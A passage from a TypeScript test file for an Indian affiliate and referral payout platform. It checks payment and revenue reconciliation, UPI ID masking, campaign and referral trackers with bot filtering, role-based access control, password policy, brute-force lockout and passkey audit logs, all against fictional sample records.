      executionMode: 'sandbox_mock',
      gatewayReference: 'MOCK-SANDBOX-1',
      idempotencyKey: 'idem_3',
      createdDate: '2026-10-18T10:00:00Z',
      paidDate: '2026-10-18T10:01:00Z',
      auditTrail: [],
    },
    {
      id: 'PAY-4',
      recipientName: 'Pending User',
      recipientIdentifier: 'p@okicici',
      recipientType: 'User',
      campaignId: 'CMP-8492',
      offerId: 'OFR-8492',
      campaignName: 'Vanguard',
      advertiserName: 'Vanguard Financial',
      relatedConversionId: 'conv_4',
      paymentMethod: 'NEFT',
      sourceAmount: 3000,
      sourceCurrency: 'INR',
      exchangeRateToInr: 1,
      amountInr: 3000,
      status: 'Pending',
      executionMode: 'live_reconciled',
      gatewayReference: 'AWAITING-DISPATCH',
      idempotencyKey: 'idem_4',
      createdDate: '2026-10-18T11:00:00Z',
      paidDate: null,
      auditTrail: [],
    },
    {
      id: 'PAY-5',
      recipientName: 'Failed User',
      recipientIdentifier: 'f@okicici',
      recipientType: 'User',
      campaignId: 'CMP-8492',
      offerId: 'OFR-8492',
      campaignName: 'Vanguard',
      advertiserName: 'Vanguard Financial',
      relatedConversionId: 'conv_5',
      paymentMethod: 'UPI',
      sourceAmount: 1200,
      sourceCurrency: 'INR',
      exchangeRateToInr: 1,
      amountInr: 1200,
      status: 'Failed',
      executionMode: 'live_reconciled',
      gatewayReference: 'ERR-TIMEOUT',
      idempotencyKey: 'idem_5',
      createdDate: '2026-10-18T12:00:00Z',
      paidDate: null,
      auditTrail: [],
    },
  ];

  const metrics = calculatePaymentSummaryMetrics(samplePayments);
  assert.equal(metrics.totalPaymentsCount, 5);
  assert.equal(metrics.paidAmountInr, 5500); // 5000 User + 500 Referral (excludes 2000 sandbox_mock!)
  assert.equal(metrics.userPaidInr, 5000);
  assert.equal(metrics.referralPaidInr, 500);
  assert.equal(metrics.sandboxPaidAmountInr, 2000);
  assert.equal(metrics.pendingAmountInr, 3000);
  assert.equal(metrics.failedAmountInr, 1200);
});

test('calculateRevenueSummaryMetrics and buildReconciledFinancialLedger reconcile Billings Received, Payments Made, Outstanding Balance, and Net Margin', () => {
  const billings: BillingTransactionRecord[] = [
    {
      id: 'BIL-1',
      invoiceNumber: 'INV-01',
      advertiserName: 'Vanguard Financial',
      campaignId: 'CMP-101',
      offerId: 'OFR-8101',
      campaignName: 'Apex Fintech Q4 Acquisition',
      sourceAmount: 50000,
      sourceCurrency: 'INR',
      exchangeRateToInr: 1,
      amountInr: 50000,
      status: 'Received',
      paymentMethod: 'RTGS',
      gatewayReference: 'RTGS-01',
      idempotencyKey: 'idem_b1',
      billingPeriod: '2026-10',
      transactionDate: '2026-10-15T10:00:00Z',
    },
    {
      id: 'BIL-2',
      invoiceNumber: 'INV-02',
      advertiserName: 'Vanguard Financial',
      campaignId: 'CMP-101',
      offerId: 'OFR-8101',
      campaignName: 'Apex Fintech Q4 Acquisition',
      sourceAmount: 20000,
      sourceCurrency: 'INR',
      exchangeRateToInr: 1,
      amountInr: 20000,
      status: 'Unpaid Invoice',
      paymentMethod: 'Net-15',
      gatewayReference: 'INV-DUE',
      idempotencyKey: 'idem_b2',
      billingPeriod: '2026-10',
      transactionDate: '2026-10-18T10:00:00Z',
    },
  ];

  const payments: PaymentRecord[] = [
    {
      id: 'PAY-10',
      recipientName: 'Aarav',
      recipientIdentifier: 'aarav@okicici',
      recipientType: 'User',
      campaignId: 'CMP-101',
      offerId: 'OFR-8101',
      campaignName: 'Apex Fintech Q4 Acquisition',
      advertiserName: 'Vanguard Financial',
      relatedConversionId: 'conv_10',
      paymentMethod: 'UPI',
      sourceAmount: 15000,
      sourceCurrency: 'INR',
      exchangeRateToInr: 1,
      amountInr: 15000,
      status: 'Paid',
      executionMode: 'live_reconciled',
      gatewayReference: 'UTR-10',
      idempotencyKey: 'idem_p10',
      createdDate: '2026-10-16T10:00:00Z',
      paidDate: '2026-10-16T10:30:00Z',
      auditTrail: [],
    },
    {
      id: 'PAY-11',
      recipientName: 'Vikram',
      recipientIdentifier: 'vikram@okicici',
      recipientType: 'Referral',
      campaignId: 'CMP-101',
      offerId: 'OFR-8101',
      campaignName: 'Apex Fintech Q4 Acquisition',
      advertiserName: 'Vanguard Financial',
      relatedConversionId: 'REF-11',
      paymentMethod: 'IMPS',
      sourceAmount: 2500,
      sourceCurrency: 'INR',
      exchangeRateToInr: 1,
      amountInr: 2500,
      status: 'Paid',
      executionMode: 'live_reconciled',
      gatewayReference: 'IMPS-11',
      idempotencyKey: 'idem_p11',
      createdDate: '2026-10-16T11:00:00Z',
      paidDate: '2026-10-16T11:30:00Z',
      auditTrail: [],
    },
  ];

  const rev = calculateRevenueSummaryMetrics(billings, payments, sampleCampaigns);
  assert.equal(rev.totalBillingsReceivedInr, 50000); // Excludes 20000 Unpaid Invoice
  assert.equal(rev.unpaidInvoicesInr, 20000);
  assert.equal(rev.totalPaymentsMadeInr, 17500); // 15000 User + 2500 Referral
  assert.equal(rev.outstandingBalanceInr, 32500); // 50000 - 17500
  assert.equal(rev.recognizedGrossBillingsInr, 70000); // 50000 + 20000
  assert.equal(rev.netRevenueMarginInr, 52500); // 70000 - 17500

  const ledger = buildReconciledFinancialLedger(billings, payments);
  assert.equal(ledger.length, 4);
  assert.equal(
    ledger.filter((e) => e.direction === 'Credit').length,
    2
  );
  assert.equal(
    ledger.filter((e) => e.direction === 'Debit').length,
    2
  );
});

test('validateAndNormalizeUpiId, maskUpiId, and hashUpiId enforce NPCI VPA format, normalize casing, and mask sensitive handles', async () => {
  const { validateAndNormalizeUpiId, maskUpiId, hashUpiId } = await import(
    './crosx-logic.ts'
  );

  const valid = validateAndNormalizeUpiId('  Aarav.Mehta@OKICICI  ');
  assert.equal(valid.valid, true);
  assert.equal(valid.normalizedUpi, 'aarav.mehta@okicici');
  assert.equal(valid.maskedUpi, 'aa***a@okicici');
  assert.equal(valid.upiHash, hashUpiId('aarav.mehta@okicici'));

  const invalidNoAt = validateAndNormalizeUpiId('aarav.okicici');
  assert.equal(invalidNoAt.valid, false);
  assert.equal(Boolean(invalidNoAt.error), true);

  const invalidSpace = validateAndNormalizeUpiId('aarav mehta@okicici');
  assert.equal(invalidSpace.valid, false);

  assert.equal(maskUpiId('ab@ybl'), 'a***@ybl');
});

test('evaluateUniversalCampaignTracker builds real persisted timeline, computes next milestone guidance, and isolates user data', async () => {
  const { evaluateUniversalCampaignTracker, hashUpiId } = await import(
    './crosx-logic.ts'
  );

  const submissions = [
    {
      id: 'SUB-1001',
      campaignId: 'CMP-101',
      clickId: 'cx_clk_u1',
      subId: 'sub_01',
      leadEmail: 'u1@example.com',
      userData: { upi_hash: hashUpiId('userone@okicici') },
      status: 'verified' as const,
      timestamp: '2026-10-18T08:00:00Z',
    },
  ];

  const conversions = [
    {
      id: 'CNV-1001',
      conversionId: 'conv_u1',
      clickId: 'cx_clk_u1',
      campaignId: 'CMP-101',
      eventType: 'kyc_approved',
      payout: 45,
      sourceCurrency: 'USD' as const,
      exchangeRateToInr: 84,
      status: 'approved' as const,
      timestamp: '2026-10-18T09:00:00Z',
    },
  ];

  const payments: PaymentRecord[] = [
    {
      id: 'PAY-1001',
      recipientName: 'User One',
      recipientIdentifier: 'userone@okicici',
      recipientType: 'User',
      campaignId: 'CMP-101',
      offerId: 'OFR-8101',
      campaignName: 'Apex Fintech Q4 Acquisition',
      advertiserName: 'Apex Financial',
      relatedConversionId: 'conv_u1',
      paymentMethod: 'UPI',
      sourceAmount: 45,
      sourceCurrency: 'USD',
      exchangeRateToInr: 84,
      amountInr: 3780,
      status: 'Paid',
      executionMode: 'live_reconciled',
      gatewayReference: 'UTR-998877',
      idempotencyKey: 'idem_u1',
      createdDate: '2026-10-18T09:10:00Z',
      paidDate: '2026-10-18T09:30:00Z',
      auditTrail: [],
    },
  ];

  // 1. User One sees their full persisted completed timeline
  const res1 = evaluateUniversalCampaignTracker(
    {
      campaignIdOrOfferId: 'OFR-8101',
      rawUpiId: 'userone@okicici',
    },
    {
      campaigns: sampleCampaigns,
      submissions,
      conversions,
      payments,
    }
  );
  assert.equal(res1.ok, true);
  assert.equal(res1.maskedUpi, 'us***e@okicici');
  assert.equal(res1.currentEventStatus, 'Payment Completed');
  assert.equal(res1.overallProgressPercent, 100);
  assert.equal(res1.nextMilestoneGuidance, null);
  assert.equal(res1.submissionId, 'SUB-1001');
  assert.equal(res1.conversionId, 'conv_u1');
  assert.equal(res1.paymentId, 'PAY-1001');

  // 2. User Two on the same campaign has NO submission and sees ZERO pending-submission tracking
  const res2 = evaluateUniversalCampaignTracker(
    {
      campaignIdOrOfferId: 'OFR-8101',
      rawUpiId: 'usertwo@ybl',
    },
    {
      campaigns: sampleCampaigns,
      submissions,
      conversions,
      payments,
    }
  );
  assert.equal(res2.ok, true);
  assert.equal(res2.hasPersistedSubmission, false);
  assert.equal(res2.submissionId, null);
  assert.equal(res2.conversionId, null);
  assert.equal(res2.paymentId, null);
  assert.equal(res2.timeline.length, 0);
  assert.equal(res2.currentEventStatus, 'No Submission Found');
  assert.equal(res2.nextMilestoneGuidance, null);
});

test('evaluateUniversalReferralTracker enforces Same-UPI policy, custom referral payout overrides, and separates attribution, qualification, and payment completion', async () => {
  const {
    evaluateUniversalReferralTracker,
    getCampaignEffectiveReferralPayoutInINR,
  } = await import('./crosx-logic.ts');

  const customCampaign: CampaignRecord = {
    ...sampleCampaigns[0],
    id: 'CMP-8492',
    offerId: 'OFR-8492',
    referralPayout: 288,
    currency: 'INR',
    exchangeRateToInr: 1,
    advancedOptions: {
      ...DEFAULT_ADVANCED_OPTIONS,
      referralFeaturesEnabled: true,
      referralLinkedEventId: 'kyc_approved',
      customPayoutEnabled: true,
      customPayoutOverrides: [
        {
          id: 'cpo-1',
          eventIdentifier: 'kyc_approved',
          advertiserPayoutInr: 7728,
          userPayoutInr: 5712,
          referralPayoutInr: 420,
          updatedAt: '2026-10-01',
        },
      ],
    },
  };

  const eff = getCampaignEffectiveReferralPayoutInINR(customCampaign);
  assert.equal(eff.amountInr, 420);
  assert.equal(eff.isCustomOverride, true);

  // 1. Same-UPI between referrer and referred user is blocked
  const sameUpiRes = evaluateUniversalReferralTracker(
    {
      campaignIdOrOfferId: 'OFR-8492',
      referrerName: 'Karan Malhotra',
      referrerUpiId: 'karan@ybl',
      referredUserName: 'Karan Alt',
      referredUserUpiId: 'KARAN@YBL',
    },
    {
      campaigns: [customCampaign],
      referrals: [],
      submissions: [],
      payments: [],
    }
  );
  assert.equal(sameUpiRes.ok, false);
  assert.equal(sameUpiRes.sameUpiCollisionBlocked, true);

  // 2. Authorized referrer sees their attributed vs qualified vs paid records
  const authRes = evaluateUniversalReferralTracker(
    {
      campaignIdOrOfferId: 'OFR-8492',
      referrerName: 'Vikramaditya Rao',
      referrerUpiId: 'vikram@okicici',
    },
    {
      campaigns: [customCampaign],
      referrals: [
        {
          id: 'REF-9401',
          campaignId: 'CMP-8492',
          offerId: 'OFR-8492',
          campaignName: 'Vanguard NeoBank Premier Card',
          referrerName: 'Vikramaditya Rao',
          referrerId: 'PRT-204',
          referrerEmail: 'v.rao@finpartners.in',
          referredUserName: 'Ananya Deshmukh',
          referredUserEmail: 'ananya@in.com',
          referredUpiHash: 'upi_sha256_99a1b2c3d4',
          sameUpiFlagged: false,
          linkedEventIdentifier: 'kyc_approved',
          attributionModel: 'first_referrer',
          conversionCompleted: true,
          payoutAmount: 420,
          currency: 'INR',
          exchangeRateToInr: 1,
          status: 'approved',
          notes: 'Approved',
          createdAt: '2026-10-19T09:14:00Z',
        },
        {
          id: 'REF-9406',
          campaignId: 'CMP-8492',
          offerId: 'OFR-8492',
          campaignName: 'Vanguard NeoBank Premier Card',
          referrerName: 'Vikramaditya Rao',
          referrerId: 'PRT-204',
          referrerEmail: 'v.rao@finpartners.in',
          referredUserName: 'Priya Subramanian',
          referredUserEmail: 'priya@in.com',
          referredUpiHash: 'upi_sha256_31f8d2a9c0',
          sameUpiFlagged: false,
          linkedEventIdentifier: 'kyc_approved',
          attributionModel: 'first_referrer',
          conversionCompleted: true,
          payoutAmount: 420,
          currency: 'INR',
          exchangeRateToInr: 1,
          status: 'pending',
          notes: 'Pending review',
          createdAt: '2026-10-19T11:05:00Z',
        },
      ],
      submissions: [],
      payments: [
        {
          id: 'PAY-9002',
          recipientName: 'Vikramaditya Rao',
          recipientIdentifier: 'PRT-204',
          recipientType: 'Referral',
          campaignId: 'CMP-8492',
          offerId: 'OFR-8492',
          campaignName: 'Vanguard NeoBank Premier Card',
          advertiserName: 'Vanguard Financial',
          relatedConversionId: 'REF-9401',
          paymentMethod: 'IMPS',
          sourceAmount: 420,
          sourceCurrency: 'INR',
          exchangeRateToInr: 1,
          amountInr: 420,
          status: 'Paid',
          executionMode: 'live_reconciled',
          gatewayReference: 'IMPS-8829104412',
          idempotencyKey: 'idem_ref_1',
          createdDate: '2026-10-19T09:30:00Z',
          paidDate: '2026-10-19T10:00:00Z',
          auditTrail: [],
        },
      ],
    }
  );
  assert.equal(authRes.ok, true);
  assert.equal(authRes.authorizedRecords.length, 2);

  // REF-9401 is Qualified, Eligible, and Paid
  const r1 = authRes.authorizedRecords.find((r) => r.referralId === 'REF-9401')!;
  assert.equal(r1.qualificationStatus, 'Qualified');
  assert.equal(r1.payoutEligibilityStatus, 'Eligible for Payout');
  assert.equal(r1.paymentStatus, 'Paid');
  assert.equal(r1.configuredReferralPayoutInr, 420);

  // REF-9406 is Attributed (Pending Conversion), Not Yet Eligible, and Not Queued
  const r2 = authRes.authorizedRecords.find((r) => r.referralId === 'REF-9406')!;
  assert.equal(r2.currentReferralStatus, 'Attributed (Pending Conversion)');
  assert.equal(r2.payoutEligibilityStatus, 'Not Yet Eligible');
  assert.equal(r2.paymentStatus, 'Not Queued');
});

// ============================================================================
// 24. Shareable Universal Tracker URLs & Click Deduplication / Bot Filtering
// ============================================================================
test('buildUniversalShareableTrackerLinks derives stable public /track/campaign and /track/referral URLs from runtime origin without trailing slashes', async () => {
  const { buildUniversalShareableTrackerLinks } = await import('./crosx-logic.ts');

  const prodLinks = buildUniversalShareableTrackerLinks('https://ops.crosx.in/');
  assert.equal(prodLinks.origin, 'https://ops.crosx.in');
  assert.equal(
    prodLinks.campaignTrackerUrl,
    'https://ops.crosx.in/track/campaign'
  );
  assert.equal(
    prodLinks.referralTrackerUrl,
    'https://ops.crosx.in/track/referral'
  );
  assert.equal(prodLinks.campaignTrackerRoute, '/track/campaign');
  assert.equal(prodLinks.referralTrackerRoute, '/track/referral');
});

test('evaluateUniversalTrackerOpenEvent filters automated bots and deduplicates repeated refreshes within 30 minutes', async () => {
  const {
    isAutomatedOrBotUserAgent,
    evaluateUniversalTrackerOpenEvent,
    calculateUniversalTrackerKpis,
  } = await import('./crosx-logic.ts');

  assert.equal(isAutomatedOrBotUserAgent('WhatsApp/2.23.20.0'), true);
  assert.equal(isAutomatedOrBotUserAgent('TelegramBot (like TwitterBot)'), true);
  assert.equal(
    isAutomatedOrBotUserAgent(
      'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Chrome/126.0'
    ),
    false
  );

  // 1. First real user visit to /track/campaign -> counted as unique open
  const firstOpen = evaluateUniversalTrackerOpenEvent({
    eventType: 'universal_campaign_tracker_open',
    ipAddress: '103.21.244.14',
    userAgent: 'Mozilla/5.0 Chrome/126.0',
    visitorFingerprintOverride: 'fp_user_01',
    timestamp: '2026-10-20T10:00:00Z',
    existingEvents: [],
  });
  assert.equal(firstOpen.countedAsUniqueClick, true);
  assert.equal(firstOpen.event.isBotFiltered, false);
  assert.equal(firstOpen.event.isDuplicateWithinWindow, false);

  // 2. Same user refreshes 5 minutes later -> recorded as visit, not counted as new unique click
  const duplicateRefresh = evaluateUniversalTrackerOpenEvent({
    eventType: 'universal_campaign_tracker_open',
    ipAddress: '103.21.244.14',
    userAgent: 'Mozilla/5.0 Chrome/126.0',
    visitorFingerprintOverride: 'fp_user_01',
    timestamp: '2026-10-20T10:05:00Z',
    existingEvents: [firstOpen.event],
  });
  assert.equal(duplicateRefresh.countedAsUniqueClick, false);
  assert.equal(duplicateRefresh.event.isDuplicateWithinWindow, true);

  // 3. Same user visits 45 minutes later (> 30m window) -> counted as a new unique click
  const laterVisit = evaluateUniversalTrackerOpenEvent({
    eventType: 'universal_campaign_tracker_open',
    ipAddress: '103.21.244.14',
    userAgent: 'Mozilla/5.0 Chrome/126.0',
    visitorFingerprintOverride: 'fp_user_01',
    timestamp: '2026-10-20T10:45:00Z',
    existingEvents: [firstOpen.event, duplicateRefresh.event],
  });
  assert.equal(laterVisit.countedAsUniqueClick, true);

  // 4. WhatsApp link preview bot -> filtered out from unique clicks
  const botPreview = evaluateUniversalTrackerOpenEvent({
    eventType: 'universal_referral_tracker_open',
    ipAddress: '157.240.1.1',
    userAgent: 'WhatsApp/2.24.12 i',
    visitorFingerprintOverride: 'fp_bot_wa',
    timestamp: '2026-10-20T10:50:00Z',
    existingEvents: [],
  });
  assert.equal(botPreview.countedAsUniqueClick, false);
  assert.equal(botPreview.event.isBotFiltered, true);

  // 5. KPI Summary aggregates strictly the 3 primary metrics
  const kpis = calculateUniversalTrackerKpis(
    [
      {
        id: 'TRK-1',
        name: 'Active S2S',
        campaignId: 'CMP-101',
        offerId: 'OFR-8101',
        campaignName: 'Campaign 101',
        trackingMethod: 'S2S',
        partnerSource: 'pub_1',
        primarySubIdParam: 'x',
        secondarySubIds: ['x1'],
        trackingUrl: 'https://trk.crosx.in/click?offer_id=OFR-8101',
        postbackCallbackUrl: '',
        clicks: 10,
        conversions: 2,
        referralConversions: 1,
        trackedPayoutInr: 1000,
        avgLatencyMs: 14,
        lastPingAt: '1m ago',
        status: 'active',
        createdAt: '2026-10-01',
      },
      {
        id: 'TRK-2',
        name: 'Paused Pixel',
        campaignId: 'CMP-101',
        offerId: 'OFR-8101',
        campaignName: 'Campaign 101',
        trackingMethod: 'Browser Pixel',
        partnerSource: 'pub_2',
        primarySubIdParam: 'x',
        secondarySubIds: ['x1'],
        trackingUrl: 'https://trk.crosx.in/pixel?offer_id=OFR-8101',
        postbackCallbackUrl: '',
        clicks: 5,
        conversions: 0,
        referralConversions: 0,
        trackedPayoutInr: 0,
        avgLatencyMs: 20,
        lastPingAt: '5m ago',
        status: 'paused',
        createdAt: '2026-10-01',
      },
    ],
    [firstOpen.event, duplicateRefresh.event, laterVisit.event, botPreview.event],
    sampleCampaigns
  );

  assert.equal(kpis.universalCampaignTrackerClicks, 2);
  assert.equal(kpis.universalCampaignTrackerTotalVisits, 3);
  assert.equal(kpis.referralTrackerClicks, 0);
  assert.equal(kpis.referralTrackerBotFiltered, 1);
  assert.equal(kpis.activeTrackers, 1);
  assert.equal(kpis.totalTrackers, 2);
});

test('Supabase 5-tier RBAC permissions and section guards enforce strict module boundaries', async () => {
  const {
    roleHasPermission,
    canRoleAccessSection,
    SUPABASE_RELATIONAL_SCHEMA_CATALOG,
  } = await import('./auth-rbac.ts');

  // 1. super_admin has full access including admins:manage
  assert.equal(roleHasPermission('super_admin', 'admins:manage'), true);
  assert.equal(roleHasPermission('super_admin', 'payments:execute'), true);
  assert.equal(canRoleAccessSection('super_admin', 'campaign-create').allowed, true);
  assert.equal(canRoleAccessSection('super_admin', 'api').allowed, true);

  // 2. admin has all operational permissions except admins:manage
  assert.equal(roleHasPermission('admin', 'admins:manage'), false);
  assert.equal(roleHasPermission('admin', 'campaigns:write'), true);
  assert.equal(roleHasPermission('admin', 'payments:execute'), true);

  // 3. operations can manage campaigns and trackers, but cannot execute payments or manage API keys
  assert.equal(canRoleAccessSection('operations', 'campaign-create').allowed, true);
  assert.equal(canRoleAccessSection('operations', 'management-tracker').allowed, true);
  assert.equal(canRoleAccessSection('operations', 'earning-payments').allowed, false);
  assert.equal(canRoleAccessSection('operations', 'api').allowed, false);

  // 4. finance can view/execute payments and revenue, but cannot create campaigns or manage postbacks
  assert.equal(canRoleAccessSection('finance', 'earning-payments').allowed, true);
  assert.equal(canRoleAccessSection('finance', 'earning-revenue').allowed, true);
  assert.equal(roleHasPermission('finance', 'payments:execute'), true);
  assert.equal(canRoleAccessSection('finance', 'campaign-create').allowed, false);
  assert.equal(canRoleAccessSection('finance', 'postback-global').allowed, false);

  // 5. read_only can view dashboards, campaigns, conversions, payments, revenue, and own profile, but zero write sections
  assert.equal(canRoleAccessSection('read_only', 'dashboard').allowed, true);
  assert.equal(canRoleAccessSection('read_only', 'campaign-all').allowed, true);
  assert.equal(canRoleAccessSection('read_only', 'earning-payments').allowed, true);
  assert.equal(canRoleAccessSection('read_only', 'profile').allowed, true);
  assert.equal(canRoleAccessSection('read_only', 'campaign-create').allowed, false);
  assert.equal(canRoleAccessSection('read_only', 'template-create').allowed, false);
  assert.equal(canRoleAccessSection('read_only', 'settings').allowed, false);

  // 6. Relational schema catalog covers all 8 modules (A through H) and 44 tables
  assert.equal(SUPABASE_RELATIONAL_SCHEMA_CATALOG.length, 44);
  const modulesPresent = new Set(
    SUPABASE_RELATIONAL_SCHEMA_CATALOG.map((t) => t.moduleCode)
  );
  assert.deepEqual(
    Array.from(modulesPresent).sort(),
    ['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H']
  );
});

test('validateEnterprisePasswordPolicy and evaluateBruteForceAttempt enforce maximum-security login rules', async () => {
  const {
    validateEnterprisePasswordPolicy,
    evaluateBruteForceAttempt,
    MAX_LOGIN_ATTEMPTS_BEFORE_LOCKOUT,
  } = await import('./auth-rbac.ts');

  const weak = validateEnterprisePasswordPolicy('short1!');
  assert.equal(weak.valid, false);
  assert.equal(weak.errors.length > 0, true);

  const strong = validateEnterprisePasswordPolicy('CrosX#Super2026!');
  assert.equal(strong.valid, true);
  assert.equal(strong.errors.length, 0);

  // Brute force lockout after 5 failed attempts
  const t0 = 1_700_000_000_000;
  let state = undefined;
  for (let i = 1; i < MAX_LOGIN_ATTEMPTS_BEFORE_LOCKOUT; i++) {
    const res = evaluateBruteForceAttempt(state, false, t0 + i * 1000);
    assert.equal(res.isLockedOut, false);
    assert.equal(res.remainingAttempts, MAX_LOGIN_ATTEMPTS_BEFORE_LOCKOUT - i);
    state = res.nextState;
  }

  // 5th failure locks the account for 15 minutes
  const fifth = evaluateBruteForceAttempt(state, false, t0 + 5000);
  assert.equal(fifth.isLockedOut, true);
  assert.equal(fifth.remainingAttempts, 0);
  assert.equal(fifth.lockoutRemainingSeconds, 900);

  // Subsequent attempt while locked remains lockedeven if password is valid
  const whileLocked = evaluateBruteForceAttempt(fifth.nextState, true, t0 + 10_000);
  assert.equal(whileLocked.isLockedOut, true);

  // After 15 minutes + 1s, a valid login clears the lockout
  const afterExpiry = evaluateBruteForceAttempt(
    fifth.nextState,
    true,
    t0 + 5000 + 15 * 60 * 1000 + 1000
  );
  assert.equal(afterExpiry.isLockedOut, false);
  assert.equal(afterExpiry.nextState.failedAttempts, 0);
});

test('deriveDeviceIdentifier and getRecentAuthActivityLogs return the last 5 login attempts with device identifiers and timestamps', async () => {
  const {
    deriveDeviceIdentifier,
    getRecentAuthActivityLogs,
  } = await import('./auth-rbac.ts');

  const fidoDevice = deriveDeviceIdentifier(
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 15_2) AppleWebKit/537.36 Chrome/131.0.0.0',
    'fido2_passkey'
  );
  assert.equal(fidoDevice.deviceType, 'Hardware Key');
  assert.equal(fidoDevice.deviceIdentifier.includes('FIDO2-KEY-9286'), true);

  const winDevice = deriveDeviceIdentifier(
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Edg/131.0.0.0',
    'password_vault'
  );
  assert.equal(winDevice.deviceType, 'Desktop');
  assert.equal(winDevice.deviceIdentifier.includes('Windows 11 Pro'), true);
  assert.equal(winDevice.deviceIdentifier.includes('Edge 131'), true);

  const sampleAuthAttempts = [
    {
      id: 'AUTH-9845',
      email: 'admin@as.crosx.in',
      actorName: 'Administrator (Super Admin)',
      status: 'success' as const,
      authMethod: 'fido2_passkey' as const,
      deviceIdentifier: 'macOS 15.2 · Chrome 131 · FIDO2-KEY-9286',
      deviceType: 'Hardware Key' as const,
      ipAddress: '103.21.244.14',
      location: 'Mumbai, IN',
      failureReason: null,
      timestamp: '2026-10-19T09:42:18Z',
    },
    {
      id: 'AUTH-9844',
      email: 'rohan.kapoor@crosx.io',
      actorName: 'Rohan Kapoor (Operations)',
      status: 'failed' as const,
      authMethod: 'password_vault' as const,
      deviceIdentifier: 'Windows 11 Pro · Edge 131 · DEV-CX-7412',
      deviceType: 'Desktop' as const,
      ipAddress: '49.36.128.91',
      location: 'Bengaluru, IN',
      failureReason: 'Invalid password hash',
      timestamp: '2026-10-19T09:18:04Z',
    },
    {
      id: 'AUTH-9843',
      email: 'elena.vance@crosx.io',
      actorName: 'Elena Vance (Super Admin)',
      status: 'success' as const,
      authMethod: 'password_vault' as const,
      deviceIdentifier: 'macOS 15.2 · Safari 18 · DEV-CX-8841',
      deviceType: 'Desktop' as const,
      ipAddress: '103.21.244.14',
      location: 'Mumbai, IN',
      failureReason: null,
      timestamp: '2026-10-19T08:51:33Z',
    },
    {
      id: 'AUTH-9842',
      email: 'unknown.ops@external-relay.net',
      actorName: 'Unrecognized Principal',
      status: 'failed' as const,
      authMethod: 'password_vault' as const,
      deviceIdentifier: 'Linux x86_64 · Firefox 132 · DEV-CX-3109',
      deviceType: 'Desktop' as const,
      ipAddress: '185.220.101.42',
      location: 'Frankfurt, DE',
      failureReason: 'Unrecognized principal',
      timestamp: '2026-10-19T08:14:50Z',
    },
    {
      id: 'AUTH-9841',
      email: 'priya.nair@crosx.io',
      actorName: 'Priya Nair (Finance Controller)',
      status: 'success' as const,
      authMethod: 'totp_mfa' as const,
      deviceIdentifier: 'iOS 18.1 · Safari 18 · DEV-CX-4410',
      deviceType: 'Mobile' as const,
      ipAddress: '122.161.55.208',
      location: 'Delhi NCR, IN',
      failureReason: null,
      timestamp: '2026-10-19T07:35:12Z',
    },
    {
      id: 'AUTH-9840',
      email: 'arjun.mehta@crosx.io',
      actorName: 'Arjun Mehta (Enterprise Ops)',
      status: 'failed' as const,
      authMethod: 'totp_mfa' as const,
      deviceIdentifier: 'macOS 15.2 · Chrome 131 · DEV-CX-6215',
      deviceType: 'Desktop' as const,
      ipAddress: '103.21.244.19',
      location: 'Pune, IN',
      failureReason: 'Expired TOTP',
      timestamp: '2026-10-19T06:48:29Z',
    },
  ];

  const last5All = getRecentAuthActivityLogs(sampleAuthAttempts, 'all', 5);
  assert.equal(last5All.length, 5);
  assert.equal(last5All[0].id, 'AUTH-9845');
  assert.equal(
    last5All.every((item) => Boolean(item.deviceIdentifier && item.timestamp)),
    true
  );

  const onlyFailed = getRecentAuthActivityLogs(
    sampleAuthAttempts,
    'failed',
    5
  );
  assert.equal(onlyFailed.length > 0, true);
  assert.equal(
    onlyFailed.every((item) => item.status === 'failed'),
    true
  );
});

test('getBiometricAuditLogsForAdmin and summarizeBiometricAuditLogs filter passkey and hardware security key events for the current admin user and verify signature counter monotonicity', async () => {
  const {
    getBiometricAuditLogsForAdmin,
    summarizeBiometricAuditLogs,
  } = await import('./auth-rbac.ts');

  const sampleBiometricLogs = [
    {
      id: 'BIO-9942',
      email: 'admin@crosx.io',
      actorName: 'Administrator (Operations Administrator)',
      credentialType: 'Touch ID Secure Enclave' as const,
      authenticatorAttachment: 'platform' as const,
      credentialId: 'cred_fido2_9286_a4f9',
      aaguid: 'fbfc3007-154e-4ecc-8c0b-6e020557d7bd',
      status: 'verified' as const,
      userVerification: 'uv_required (Biometric Match)' as const,
      signCount: 42,
      deviceIdentifier: 'macOS 15.2 · Chrome 131 · FIDO2-KEY-9286',
      ipAddress: '103.21.244.14',
      location: 'Mumbai, IN',
      rpId: 'crosx.io',
      failureReason: null,
      timestamp: '2026-10-19T09:42:18Z',
    },
    {
      id: 'BIO-9939',
      email: 'admin@crosx.io',
      actorName: 'Administrator (Operations Administrator)',
      credentialType: 'YubiKey 5C NFC' as const,
      authenticatorAttachment: 'cross-platform' as const,
      credentialId: 'cred_yk5c_7712_b81e',
      aaguid: '2fc0579f-8113-47ea-b116-bb5a8db9202a',
      status: 'verified' as const,
      userVerification: 'pin_verified (Hardware FIDO2 PIN)' as const,
      signCount: 19,
      deviceIdentifier: 'macOS 15.2 · Chrome 131 · YUBIKEY-5C-7712',
      ipAddress: '103.21.244.14',
      location: 'Mumbai, IN',
      rpId: 'crosx.io',
      failureReason: null,
      timestamp: '2026-10-19T08:15:44Z',
    },
    {
      id: 'BIO-9935',
      email: 'admin@crosx.io',
      actorName: 'Administrator (Operations Administrator)',
      credentialType: 'Titan Security Key' as const,
      authenticatorAttachment: 'cross-platform' as const,
      credentialId: 'cred_titan_3104_c90d',
      aaguid: '42b4fb4a-2866-43b2-9bf7-6c6669c2e5d3',
      status: 'failed' as const,
      userVerification: 'uv_failed (Assertion Rejected)' as const,
      signCount: 7,
      deviceIdentifier: 'Linux x86_64 · Chrome 131 · TITAN-USB-3104',
      ipAddress: '103.21.244.19',
      location: 'Pune, IN',
      rpId: 'crosx.io',
      failureReason: 'Hardware key touch presence timed out',
      timestamp: '2026-10-18T21:12:09Z',
    },
    {
      id: 'BIO-9931',
      email: 'admin@crosx.io',
      actorName: 'Administrator (Operations Administrator)',
      credentialType: 'FIDO2 Passkey' as const,
      authenticatorAttachment: 'platform' as const,
      credentialId: 'cred_fido2_9286_a4f9',
      aaguid: 'fbfc3007-154e-4ecc-8c0b-6e020557d7bd',
      status: 'verified' as const,
      userVerification: 'uv_required (Biometric Match)' as const,
      signCount: 41,
      deviceIdentifier: 'macOS 15.2 · Chrome 131 · FIDO2-KEY-9286',
      ipAddress: '103.21.244.14',
      location: 'Mumbai, IN',
      rpId: 'crosx.io',
